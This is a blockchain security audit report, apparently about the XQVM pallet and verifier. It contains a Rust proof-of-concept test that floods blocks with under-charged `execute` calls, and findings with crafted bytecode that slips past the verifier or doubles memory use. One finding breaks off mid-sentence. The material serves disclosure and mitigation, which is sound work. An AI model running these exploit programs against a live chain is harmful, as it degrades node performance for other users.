//! with `Utility::batch` calls to `execute`, sized exactly as `CheckWeight`
//! admits them. Each block is built the way an author builds it (one
//! `BlockBuilder_apply_extrinsic` per transaction) and imported the way every
//! other node imports it (one `Core_execute_block`).
//!
//! * A, control: `HALT` then 2,047 `NOP`s, 0 output slots.
//! * B, attack:  `HALT` then 2,047 `TARGET`s, 256 output slots.
//! * C:          `HALT` then 2,047 `TARGET`s, 0 output slots (labels only).
//!
//! A, B and C are charged the same weight per call. Then two max-step loops
//! compare the per-step cost of a loop over 2,047 `TARGET`s with the same loop
//! over one `TARGET` and 2,046 `NOP`s.

use codec::{Decode, Encode};
use frame_support::{
    dispatch::{DispatchClass, GetDispatchInfo},
    traits::Get,
};
use quip_protocol_runtime::{
    native_tx_extension, Address, Block, Header, Nonce, Runtime, RuntimeCall, RuntimeGenesisConfig,
    Signature, SignedPayload, TxExtension, UncheckedExtrinsic, SLOT_DURATION, UNIT, WASM_BINARY,
};
use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
use sc_executor::WasmExecutor;
use sp_consensus_babe::{
    digests::{PreDigest, SecondaryPlainPreDigest},
    Slot, BABE_ENGINE_ID,
};
use sp_core::{
    traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
    Pair as _, H256,
};
use sp_io::{SubstrateHostFunctions, TestExternalities};
use sp_runtime::{
    generic,
    traits::{BlakeTwo256, Hash as _, Header as _},
    ApplyExtrinsicResult, BuildStorage, Digest, DigestItem, StateVersion, Storage,
};
use std::time::Instant;

type Executor = WasmExecutor<SubstrateHostFunctions>;

const TARGET: u8 = 0x00;
const JUMP1: u8 = 0x01;
const NOP: u8 = 0xF0;
const HALT: u8 = 0xFF;

/// Wrap an instruction stream in the XQBC v1 container: magic, version, two
/// slot bytes, big-endian code length and CRC-32, then the code.
fn container(code: Vec<u8>) -> Vec<u8> {
    let crc = code.iter().fold(!0u32, |mut crc, &byte| {
        crc ^= u32::from(byte);
        for _ in 0..8 {
            crc = if crc & 1 == 1 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
        }
        crc
    });
    let mut out = b"XQBC".to_vec();
    out.extend([1, 0, 0]);
    out.extend((code.len() as u32).to_be_bytes());
    out.extend((!crc).to_be_bytes());
    out.extend(code);
    out
}

/// One runtime API call, made the way the node makes it.
fn call(executor: &Executor, state: &mut TestExternalities, method: &str, data: &[u8]) -> Vec<u8> {
    static CODE_HASH: std::sync::OnceLock<Vec<u8>> = std::sync::OnceLock::new();
    let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
    let fetcher = WrappedRuntimeCode(wasm.into());
    let code = RuntimeCode {
        code_fetcher: &fetcher,
        heap_pages: None,
        hash: CODE_HASH.get_or_init(|| sp_core::blake2_256(wasm).to_vec()).clone(),
    };
    let (result, native) = executor.call(&mut state.ext(), &code, method, data, CallContext::Onchain);
    assert!(!native, "{method} must run in Wasm");
    result.unwrap_or_else(|error| panic!("{method} failed: {error}"))
}

fn header_for(number: u32, parent: H256, slot: u64) -> Header {
    let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
        authority_index: 0,
        slot: Slot::from(slot),
    });
    Header::new(
        number,
        H256::zero(),
        H256::zero(),
        parent,
        Digest { logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())] },
    )
}

fn timestamp(slot: u64) -> UncheckedExtrinsic {
    generic::UncheckedExtrinsic::<Address, RuntimeCall, Signature, TxExtension>::new_bare(
        pallet_timestamp::Call::<Runtime>::set { now: SLOT_DURATION * slot }.into(),
    )
    .into()
}

fn execute(program_hash: H256, output_slots: u32, step_limit: u64) -> RuntimeCall {
    pallet_xqvm::Call::<Runtime>::execute {
        program_hash,
        calldata: Default::default(),
        output_slots,
        step_limit,
    }
    .into()
}

fn batch(program_hash: H256, output_slots: u32, calls: usize) -> RuntimeCall {
    pallet_utility::Call::<Runtime>::batch {
        calls: vec![execute(program_hash, output_slots, 1); calls],
    }
    .into()
}

struct Outcome {
    calls: usize,
    txs: usize,
    charged_s: f64,
    fee_quip: f64,
    author_s: f64,
    import_s: f64,
    events_mb: f64,
}

#[test]
#[allow(non_snake_case)]
fn test_POC_ExecuteChargesNeitherLabelsNorOutputSlots() {
    let executor = Executor::builder().build();

    // Setup: one ordinary account. No role, no privilege.
    let attacker = HybridPair::from_seed_slice(&[0xA7; 32]).expect("valid seed");
    let attacker_id = account_id_from_public(&attacker.public());
    let genesis: Storage = RuntimeGenesisConfig {
        balances: pallet_balances::GenesisConfig {
            balances: vec![(attacker_id.clone(), 1_000 * UNIT)],
            ..Default::default()
        },
        ..Default::default()
    }
    .build_storage()
    .expect("genesis builds");
    let genesis_hash =
        TestExternalities::new(genesis.clone()).execute_with(|| frame_system::BlockHash::<Runtime>::get(0));

    let sign = |call: RuntimeCall, nonce: Nonce| -> UncheckedExtrinsic {
        TestExternalities::new(genesis.clone()).execute_with(|| {
            let ext = native_tx_extension(generic::Era::Immortal, nonce, 0);
            let payload = SignedPayload::new(call.clone(), ext.clone()).expect("payload builds");
            let signature = payload.using_encoded(|bytes| HybridTxSignature::sign(&attacker, bytes));
            generic::UncheckedExtrinsic::new_signed(call, Address::Id(attacker_id.clone()), signature, ext).into()
        })
    };

    // The four programs. A, B and C are the same 2,063 bytes and stop on step 1.
    let mut halt_nops = vec![HALT];
    halt_nops.extend(vec![NOP; 2_047]);
    let mut halt_targets = vec![HALT];
    halt_targets.extend(vec![TARGET; 2_047]);
    let mut loop_targets = vec![TARGET; 2_047];
    loop_targets.extend([JUMP1, 0]);
    let mut loop_nops = vec![TARGET];
    loop_nops.extend(vec![NOP; 2_046]);
    loop_nops.extend([JUMP1, 0]);
    let programs: Vec<Vec<u8>> =
        [halt_nops, halt_targets, loop_targets, loop_nops].into_iter().map(container).collect();
    assert_eq!(programs[0].len(), 2_063);
    assert_eq!(programs[0].len(), programs[1].len());
    assert_eq!(programs[2].len(), programs[3].len());
    let hashes: Vec<H256> = programs.iter().map(|p| BlakeTwo256::hash(p)).collect();
    let (h_nops, h_targets, h_loop_targets, h_loop_nops) = (hashes[0], hashes[1], hashes[2], hashes[3]);

    // Block 1: store all four through the extrinsic, so the verifier accepts them.
    let mut state = TestExternalities::new(genesis.clone());
    call(&executor, &mut state, "Core_initialize_block", &header_for(1, genesis_hash, 1).encode());
    let mut xts = vec![timestamp(1)];
    for (nonce, bytecode) in programs.iter().enumerate() {
        xts.push(sign(
            pallet_xqvm::Call::<Runtime>::store_program { bytecode: bytecode.clone().try_into().unwrap() }.into(),
            nonce as Nonce,
        ));
    }
    for xt in &xts {
        let out = call(&executor, &mut state, "BlockBuilder_apply_extrinsic", &xt.encode());
        assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
    }
    let out = call(&executor, &mut state, "BlockBuilder_finalize_block", &[]);
    let block1 = Block { header: Header::decode(&mut &out[..]).unwrap(), extrinsics: xts };
    let mut parent_state = TestExternalities::new(genesis.clone());
    call(&executor, &mut parent_state, "Core_execute_block", &block1.encode());
    parent_state.commit_all().expect("commit");
    let (raw, root) = parent_state.into_raw_snapshot();
    let parent = || TestExternalities::from_raw_snapshot(raw.clone(), root, StateVersion::V1);
    let parent_hash = block1.header.hash();
    let first_nonce = programs.len() as Nonce;
    for hash in &hashes {
        assert!(parent().execute_with(|| pallet_xqvm::Programs::<Runtime>::contains_key(hash)));
    }

    let limits = <Runtime as frame_system::Config>::BlockWeights::get();
    let normal = limits.get(DispatchClass::Normal);
    let (max_total, max_ext, base_ext) =
        (normal.max_total.unwrap(), normal.max_extrinsic.unwrap(), normal.base_extrinsic);
    let normal_used =
        |s: &mut TestExternalities| s.execute_with(|| *frame_system::BlockWeight::<Runtime>::get().get(DispatchClass::Normal));
    let free_balance = |s: &mut TestExternalities| s.execute_with(|| frame_system::Account::<Runtime>::get(&attacker_id).data.free);
    let events_bytes = |s: &mut TestExternalities| {
        s.execute_with(|| {
            sp_io::storage::get(&frame_support::storage::storage_prefix(b"System", b"Events"))
                .map(|v| v.len())
                .unwrap_or(0)
        })
    };

    // Author block 2 from `xts`, then import it on a fresh copy of the parent.
    let author_and_import = |xts: Vec<UncheckedExtrinsic>, s: &mut TestExternalities| -> (f64, f64, Block) {
        let start = Instant::now();
        for xt in &xts {
            let out = call(&executor, s, "BlockBuilder_apply_extrinsic", &xt.encode());
            let result = ApplyExtrinsicResult::decode(&mut &out[..]).unwrap();
            assert!(result.is_ok(), "{result:?}");
        }
        let out = call(&executor, s, "BlockBuilder_finalize_block", &[]);
        let author_s = start.elapsed().as_secs_f64();
        let mut extrinsics = vec![timestamp(2)];
        extrinsics.extend(xts);
        let block = Block { header: Header::decode(&mut &out[..]).unwrap(), extrinsics };
        let mut peer = parent();
        let start = Instant::now();
        call(&executor, &mut peer, "Core_execute_block", &block.encode());
        (author_s, start.elapsed().as_secs_f64(), block)
    };

    // Fill the Normal class with batches of single-step `execute` calls,
    // largest first, each sized to the headroom `CheckWeight` leaves.
    let open_block = || {
        let mut s = parent();
        call(&executor, &mut s, "Core_initialize_block", &header_for(2, parent_hash, 2).encode());
        let out = call(&executor, &mut s, "BlockBuilder_apply_extrinsic", &timestamp(2).encode());
        assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
        s
    };
    let fill = |program: H256, output_slots: u32| -> Outcome {
        // Size every batch on a scratch copy, reading the real `BlockWeight`
        // after each one, so the timed run below is pure authoring.
        let mut scratch = open_block();
        let declared = |c: usize, nonce: Nonce| sign(batch(program, output_slots, c), nonce).get_dispatch_info().total_weight().ref_time();
        let mut nonce = first_nonce;
        let mut xts = Vec::new();
        let mut calls = 0usize;
        loop {
            let room = max_total
                .ref_time()
                .saturating_sub(normal_used(&mut scratch).ref_time())
                .saturating_sub(base_ext.ref_time())
                .min(max_ext.ref_time());
            let (one, two) = (declared(1, nonce), declared(2, nonce));
            if one > room {
                break;
            }
            let per_call = two - one;
            let mut c = ((room - (one - per_call)) / per_call) as usize;
            while c > 1 && declared(c, nonce) > room {
                c -= 1;
            }
            let xt = sign(batch(program, output_slots, c), nonce);
            let out = call(&executor, &mut scratch, "BlockBuilder_apply_extrinsic", &xt.encode());
            assert_eq!(ApplyExtrinsicResult::decode(&mut &out[..]).unwrap(), Ok(Ok(())));
            xts.push(xt);
            calls += c;
            nonce += 1;
        }
        let txs = xts.len();
        let mut s = open_block();
        let balance_before = free_balance(&mut s);
        let (author_s, import_s, _block) = author_and_import(xts, &mut s);
        let charged = normal_used(&mut s);
        Outcome {
            calls,
            txs,
            charged_s: charged.ref_time() as f64 / 1e12,
            fee_quip: (balance_before - free_balance(&mut s)) as f64 / UNIT as f64,
            author_s,
            import_s,
            events_mb: events_bytes(&mut s) as f64 / 1e6,
        }
    };

    let a = fill(h_nops, 0);
    let b = fill(h_targets, 256);
    let c = fill(h_targets, 0);
    for (name, o) in [("A control (NOPs, 0 slots)   ", &a), ("B attack (TARGETs, 256 slots)", &b), ("C labels only (TARGETs, 0)  ", &c)] {
        println!(
            "[block] {name}: {} execute calls in {} batches | charged {:.3} s | fee {:.3} QUIP | author {:.2} s | import {:.2} s | System::Events {:.1} MB",
            o.calls, o.txs, o.charged_s, o.fee_quip, o.author_s, o.import_s, o.events_mb
        );
    }
    println!(
        "[block] per call, real vs charged: A {:.1} us, B {:.1} us, C {:.1} us, charged {:.1} us",
        a.import_s * 1e6 / a.calls as f64,
        b.import_s * 1e6 / b.calls as f64,
        c.import_s * 1e6 / c.calls as f64,
        a.charged_s * 1e6 / a.calls as f64,
    );
    assert_eq!(a.calls, b.calls, "the attack block holds exactly as many calls as the control");
    assert!((a.charged_s - b.charged_s).abs() < 1e-6, "and is charged exactly the same weight");
    assert!(b.events_mb > 40.0, "tens of MB of events for the same fee");
    assert!(c.import_s > a.import_s, "labels cost real time");

    // Per step: two max-step loops per block, each failing on its step limit
    // (the failure path keeps the full charge).
    // Two transactions at `MaxStepLimit` overshoot the class by their base
    // extrinsic weight, so use the largest step count at which two fit.
    let limit: u64 = <Runtime as pallet_xqvm::Config>::MaxStepLimit::get();
    let step_weight = <Runtime as pallet_xqvm::Config>::WeightPerStep::get().ref_time();
    let at_limit = sign(execute(h_loop_targets, 0, limit), first_nonce).get_dispatch_info().total_weight().ref_time();
    let per_tx_budget = max_total.ref_time() / 2 - base_ext.ref_time();
    let max_steps = limit - at_limit.saturating_sub(per_tx_budget).div_ceil(step_weight);
    let per_step = |program: H256| -> (f64, f64, f64) {
        let mut s = open_block();
        let xts = vec![
            sign(execute(program, 0, max_steps), first_nonce),
            sign(execute(program, 0, max_steps), first_nonce + 1),
        ];
        let (author_s, import_s, _) = author_and_import(xts, &mut s);
        let charged = normal_used(&mut s).ref_time() as f64 / 1e12;
        (charged, author_s, import_s)
    };
    let (charged_d, author_d, import_d) = per_step(h_loop_targets);
    let (charged_e, author_e, import_e) = per_step(h_loop_nops);
    let steps = 2.0 * max_steps as f64;
    println!(
        "[steps] 2 x {max_steps} steps, loop over 2,047 TARGETs: charged {charged_d:.3} s | author {author_d:.2} s | import {import_d:.2} s | {:.1} ns/step",
        import_d * 1e9 / steps
    );
    println!(
        "[steps] 2 x {max_steps} steps, loop over 1 TARGET + NOPs: charged {charged_e:.3} s | author {author_e:.2} s | import {import_e:.2} s | {:.1} ns/step",
        import_e * 1e9 / steps
    );
    println!(
        "[steps] charged per step: {:.1} ns",
        <Runtime as pallet_xqvm::Config>::WeightPerStep::get().ref_time() as f64 / 1e3
    );
    assert!((charged_d - charged_e).abs() < 1e-6, "both loops are charged the same");
    assert!(import_d > import_e, "the 2,047-label loop costs more per step");
}
```

<a id="w1-011"></a>

### W1-011: Instruction Next Lexical Pairing Closes Wrong Frame

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `011-instruction-next-lexical-pairing-closes-wrong-frame.md` |

**Report heading.** Jumping into a loop lets XQVM programs slip past the verifier

#### Summary

The XQVM verifier matches each loop's closing instruction to a loop by its position in the code, while the VM closes whichever loop is open at runtime. A program that jumps into a loop therefore passes verification and then fails with faults the verifier is meant to rule out. The VM still stops these programs cleanly, so this is safe, but the verifier's guarantee does not hold.

#### Description

`store_program` accepts bytecode from any signed account and admits it only if `xqvm::verifier::verify` passes ([lib.rs#L506-555](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L506-555)). `execute` later runs stored programs without verifying them again ([lib.rs#L637-712](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L637-712)). The pallet states what this buys: an accepted program "cannot fail `execute` for a reason the verifier covers" ([lib.rs#L480-485](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L480-485)).

The verifier and the VM disagree about loops. The verifier pairs each `NEXT` with the most recent `RANGE` or `ITER` in code order and gives it a back-edge to that loop's body only ([bytecode.rs#L471-L481](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L471-L481)). The VM advances whichever frame is on top of its loop stack and returns to the body recorded when that loop actually started ([vm.rs#L1197-L1239](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1197-L1239), [vm.rs#L788-L794](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L788-L794)).

Jumps make the two disagree. A jump only needs an existing label, so it can land inside another loop's body ([scan.rs#L109-L121](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/verifier/scan.rs#L109-L121), [bytecode.rs#L515-L519](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L515-L519)). If a program jumps past an inner `RANGE` to the `TARGET` before that loop's `NEXT`, the `NEXT` closes the outer loop at runtime and sends execution back to the outer body, along an edge the verifier's graph does not contain.

The loop-balance check does not catch this. It only fires when both a loop's entry depth and its exit depth are known, and a loop whose own `NEXT` the verifier cannot reach keeps an exit of `Top` ([bytecode.rs#L386-L395](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L386-L395), [bytecode.rs#L607-L615](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L607-L615)). The register checks and the join-point check skip unreachable blocks in the same way ([uninit.rs#L110-L156](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/uninit.rs#L110-L156), [register.rs#L171-L173](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L171-L173), [bytecode.rs#L627-L628](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L627-L628)).

```rust
if let (DepthValue::Known(e), DepthValue::Known(x)) = (&entry, &exit)
    && e != x
{
    return Err(VerifierError::LoopStackImbalance {
```

The same trick defeats the register checks. A loop body that reads a register, clears it with `DROP` and then jumps to the inner `NEXT` passes verification, because the verifier never sees the path back to the read. The second lap reads the cleared register, and the VM reports a type mismatch instead of the `UnsetRegister` fault the XQVM specification assigns to that case ([SPEC.md#L212-L222](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/spec/xqvm/SPEC.md#L212-L222), [vm.rs#L2775-L2785](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L2775-L2785)).

The gap does not need unreachable code. In the 22-byte program below, a conditional jump decides whether the inner `RANGE` runs, so both loops stay reachable and both pass the balance check with known, equal depths. At runtime the jump is always taken, so the inner `NEXT` keeps looping the outer body and every lap leaves one extra value on the stack.

```text
0x00  11 00      PUSH1 0
0x02  12 23 28   PUSH2 9000
0x05  08         RANGE          ; loop A
0x06  11 01      PUSH1 1        ; one extra value per lap
0x08  11 01      PUSH1 1        ; condition, always true
0x0A  02 00      JUMPI1 .0      ; skips the inner RANGE
0x0C  11 00      PUSH1 0
0x0E  11 01      PUSH1 1
0x10  08         RANGE          ; loop B
0x11  00         TARGET .0
0x12  07         NEXT           ; verifier: closes B, VM: closes A
0x13  10         POP
0x14  07         NEXT           ; verifier: closes A
0x15  FF         HALT
```

The run stops with `StackOverflow` at offset 0x08 once the stack holds 8,192 values, at step 40,960, far below the `MaxStepLimit` of 20,888,489 ([configs/mod.rs#L558-570](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L558-570)). With a loop count of 1 instead of 9,000, loop A ends after one lap and the `NEXT` at 0x14 fails with `NoActiveLoop`, another fault the verifier claims to exclude.

The same code ships in `xqvm` 0.5.0 ([bytecode.rs#L484-L485](https://github.com/QuipNetwork/xquad/blob/a99f7d2e8956b70453dc6d5e4c1b1705a27d9802/xqvm/src/dataflow/bytecode.rs#L484-L485), [bytecode.rs#L614](https://github.com/QuipNetwork/xquad/blob/a99f7d2e8956b70453dc6d5e4c1b1705a27d9802/xqvm/src/dataflow/bytecode.rs#L614)), which the compute mempool uses to verify job-spec transform programs at registration and to run them on every submitted solution ([xqvm.rs#L63-79](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/xqvm.rs#L63-79), [xqvm.rs#L105-165](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/quantum-compute-mempool/src/xqvm.rs#L105-165)). It is unchanged on xquad `main` ([bytecode.rs#L614](https://github.com/QuipNetwork/xquad/blob/249fea52c8de5dabdb0b08fb1523442f701b5403/xqvm/src/dataflow/bytecode.rs#L614)), and the live testnet runtime (spec 119) contains the 0.4.0 verifier.

#### Impact (Low)

The chain stays safe: the VM catches every fault this causes, so only the failing call is lost and no state, funds or other users are affected. What breaks is the verifier's guarantee, because it admits programs it promises to reject.

#### Mitigation

- Reject any jump whose target lies in a different loop body than the jump itself, in either direction, so every `NEXT` closes the loop it is paired with in code ([bytecode.rs#L515-L519](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L515-L519)). A stricter balance check alone does not stop the program above.
- As defence in depth, treat a reachable loop whose exit depth is not `Known` as `LoopStackImbalance` instead of accepting it ([bytecode.rs#L607-L615](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L607-L615)).
- Report an unset read in `EQUALITY` as `UnsetRegister`, the way `require_vec_int` already does ([vm.rs#L1129-L1139](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1129-L1139)).
- Ship the fix in both `xqvm` 0.4.0, used by `pallet-xqvm`, and 0.5.0, used by the compute mempool, with regression tests for jumps into and out of loop bodies.

<a id="w1-013"></a>

### W1-013: Vm exec_energy clones sample before allocation charge

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `013-vm-exec-energy-clones-sample-before-allocation-charge.md` |

**Report heading.** One XQVM Call Can Hold Twice Its Memory Limit Because ENERGY Copies The Sample For Free

#### Summary

Every program the chain runs gets a memory limit, but the instruction that computes a sample's energy first makes a full copy of the sample and never counts it. A program that fills its limit with one sample and then asks for its energy makes every node that runs it hold twice the memory the chain allows, and these hidden copies add up across a block.

#### Description

Any signed account can store an XQVM program with `store_program` and run it with `execute`. Each run gets a fresh memory budget of `MaxVmMemory`, 16 MiB ([lib.rs#L675-681](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L675-681), [mod.rs#L547](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L547)).

The runtime sizes that budget as one eighth of the 128 MiB heap a node uses to run a block, so the rest of the block keeps its room ([mod.rs#L530-547](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L530-547)). A runtime test asserts that share ([mod.rs#L907-924](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/configs/mod.rs#L907-924)), and the pallet describes the budget as what a program "may ask the runtime to hold" ([lib.rs#L127-133](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L127-133)).

The VM keeps that bound by charging the budget before it allocates, as its specification requires ([SPEC.md#L142-144](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/spec/xqvm/SPEC.md?plain=1#L142-144)). Copying instructions follow the same rule: `INPUT`, for example, charges for its copy before making it ([vm.rs#L1582-1590](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L1582-1590)).

`ENERGY` breaks the rule. It charges CPU steps for the work, copies the whole sample, and only afterwards checks that the sample and the model have the same size ([vm.rs#L3131-3139](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/vm.rs#L3131-3139), [model.rs#L268-274](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/model.rs#L268-274)):

```rust
self.charge_steps(pos, model_eval_steps(widen(sample_len), widen(terms)))?;
let sample_values: Vec<i64> = match self.reg(sample) {
    RegVal::Sample(s) => s.values.clone(), // full copy, never charged to the budget
    _ => unreachable!("sample register type checked above"),
};
let RegVal::Model(m) = self.reg(model) else {
    unreachable!("model register type checked above")
};
let energy = m.energy(&sample_values).map_err(at_pos(pos))?; // the size check is in here
```

The copy is not needed, because `energy` only reads the sample. xquad's own embedding guide lists `ENERGY` as an instruction that "Allocates nothing" ([admissibility.md#L151](https://gitlab.com/quip.network/xquad/-/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/docs/book/src/embedding/admissibility.md?plain=1#L151)).

A program can spend its whole budget on one sample, create an empty model and call `ENERGY`. The verifier accepts it. When it runs, the budget reads exactly 16 MiB while the node holds two 16 MiB buffers, and the call then fails the size check but is still included in the block.

One such call holds a quarter of the runtime heap instead of the eighth the runtime is sized for. The same program without `ENERGY` holds 16 MiB.

The copies also add up across a block. Every node other than the block's author re-runs the whole block in one runtime heap, and that heap reus

<a id="w1-014"></a>

### W1-014: XQVM verifier counts writes in dead code as real

| Field | Value |
|---|---|
| Severity | Low |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `014-xqvm-verifier-counts-writes-in-dead-code-as-real.md` |

XQVM verifier counts writes in dead code as real

#### Summary

The checker that runs when an XQVM program is uploaded treats some unreachable code as if it runs. A program can pass the check even though its only real path reads a register that was never set. The program is stored, and every run of it fails, which breaks the pallet's promise that a stored program cannot fail for a reason the checker covers.

#### Description

`store_program` runs the xqvm verifier once, at [lib.rs:529](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L529), and `execute` runs the stored bytes without checking them again ([lib.rs:662-681](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L662-681)). The pallet documents that an accepted program "cannot fail `execute` for a reason the verifier covers" ([lib.rs:482-486](https://gitlab.com/quip.network/quip-validator/-/blob/28e2436e57f07057e56f25d62fb664d2714581d4/pallets/xqvm/src/lib.rs#L482-486)).

The verifier's `build_cfg` starts a new basic block at every `TARGET` and after every jump. A block that ends in `HALT` gets no outgoing edge ([bytecode.rs:551](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L551)), and only the block of the last `HALT` becomes the exit ([bytecode.rs:482-490](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/bytecode.rs#L482-L490)).

The CFG adds a block as a node only if it is the entry, the exit, or one end of an edge ([cfg.rs:126-138](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/cfg.rs#L126-L138)). An unreachable block that follows an unconditional jump and ends in `HALT`, and is not the exit, is therefore never a node.

The register type check and the must-init check do not use the real block boundaries. They rebuild each block's range from the sorted node list, running from one node to the next ([register.rs:211-226](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L211-L226), [uninit.rs:205-218](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/uninit.rs#L205-L218)). The missing block is merged into the range of the live block before it.

```rust
// xqvm/src/dataflow/register.rs:211-226
fn block_ranges(cfg: &Cfg<BlockId>, code_len: usize) -> Vec<(usize, usize)> {
    let mut starts: Vec<BlockId> = cfg.nodes().to_vec();
    starts.sort_unstable();
    starts
        .iter()
        .enumerate()
        .map(|(i, &s)| {
            let end = starts.get(i + 1).copied().unwrap_or(code_len);
            (s, end)
        })
        .collect()
}
```

Both checks then apply the dead block's register writes to the live block's output. That output flows along the live jump into the target block, so a read there passes as if the register had been written. A dead `INPUT` is the strongest case, because it writes the "any type" state that satisfies every type requirement ([reg\_type.rs:277](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/verifier/reg_type.rs#L277)).

For example, the 12-byte program `01 00 0B 05 FF 00 0A 05 10 01 00 FF` passes `verify`:

```
0x00  JUMP1 .0    ; jump to the TARGET at 0x05
0x02  STOW r5     ; dead, never runs
0x04  HALT        ; dead block ends here, so it gets no edge and no node
0x05  TARGET .0
0x06  LOAD r5     ; verifier: r5 is Int. VM: r5 is unset
0x08  POP
0x09  JUMP1 .0
0x0B  HALT        ; exit, so the dead block is not chosen as the exit
```

At runtime the VM finds `r5` unset and returns `UnsetRegister { pos: 6, reg: 5 }`, which the pallet reports as `VmUnsetRegister`. Without the dead `STOW`, `verify` rejects the program with `ReadUnsetRegister`, as it should.

The merge also works in reverse: a valid program with an unset read inside dead code is rejected. Both directions contradict the verifier spec, which says dead code after unconditional jumps is skipped ([VERIFIER.md:136-137](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/spec/xqvm/VERIFIER.md#L136-L137)). The existing dead-code tests only cover a dead block that falls through into a `TARGET`. That block gets an edge, so it is skipped correctly.

